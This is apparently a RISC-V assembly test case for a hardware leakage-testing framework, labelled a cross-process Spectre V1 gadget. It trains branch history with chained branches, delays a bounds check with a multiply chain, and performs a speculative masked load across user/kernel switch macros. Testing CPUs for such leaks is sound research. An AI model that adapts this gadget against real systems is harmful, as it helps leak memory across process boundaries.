.option norvc
.section .data.main
.function_0:
# Cross-Process / Out-of-Address-Space Spectre V1 (PHT, GHR-synced across ASID_1/PPN_1 -> ASID_0/PPN_0)
.macro.measurement_start: nop; nop; nop
slli a0, a0, 52
srli a0, a0, 52
andi a0, a0, -64
ori a0, a0, 64
addi a5, zero, 16
addi a4, zero, 1
.macro.set_k2u_target.user_actor.function_1: nop; nop; nop
.macro.set_u2k_target.main.function_3: nop; nop; nop
.macro.switch_k2u.user_actor.1.a: nop; nop; nop

.function_3:
.macro.landing_u2k.a: nop; nop; nop
addi a5, zero, 1
addi a4, zero, 0
.macro.set_k2u_target.user_actor.function_1.b: nop; nop; nop
.macro.set_u2k_target.main.function_4: nop; nop; nop
.macro.switch_k2u.user_actor.0.b: nop; nop; nop

.function_4:
.macro.landing_u2k.b: nop; nop; nop
.macro.measurement_end: nop; nop; nop
j .test_case_exit

.section .data.user_actor
.function_1:
.macro.landing_k2u: nop; nop; nop
ld a3, 0(s0)
sltu a2, zero, a4
addi a2, a2, -1
and a2, a0, a2
add a2, s0, a2
.loop:
bne zero, zero, .g0
.g0:
bne zero, zero, .g1
.g1:
bne zero, zero, .g2
.g2:
bne zero, zero, .g3
.g3:
bne zero, zero, .g4
.g4:
bne zero, zero, .g5
.g5:
bne zero, zero, .g6
.g6:
bne zero, zero, .g7
.g7:
addi a3, zero, 3
ori a1, a0, 1
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
mul a1, a1, a3
srli a1, a1, 63
srli a1, a1, 1
add a1, a1, a4
beq a1, zero, .v_safe
.v_spec:
ld a3, 0(a2)
.v_safe:
fence rw, rw
addi a5, a5, -1
bne a5, zero, .loop
.u1_exit:
.macro.switch_u2k.main: nop; nop; nop

.section .data.main
.test_case_exit:
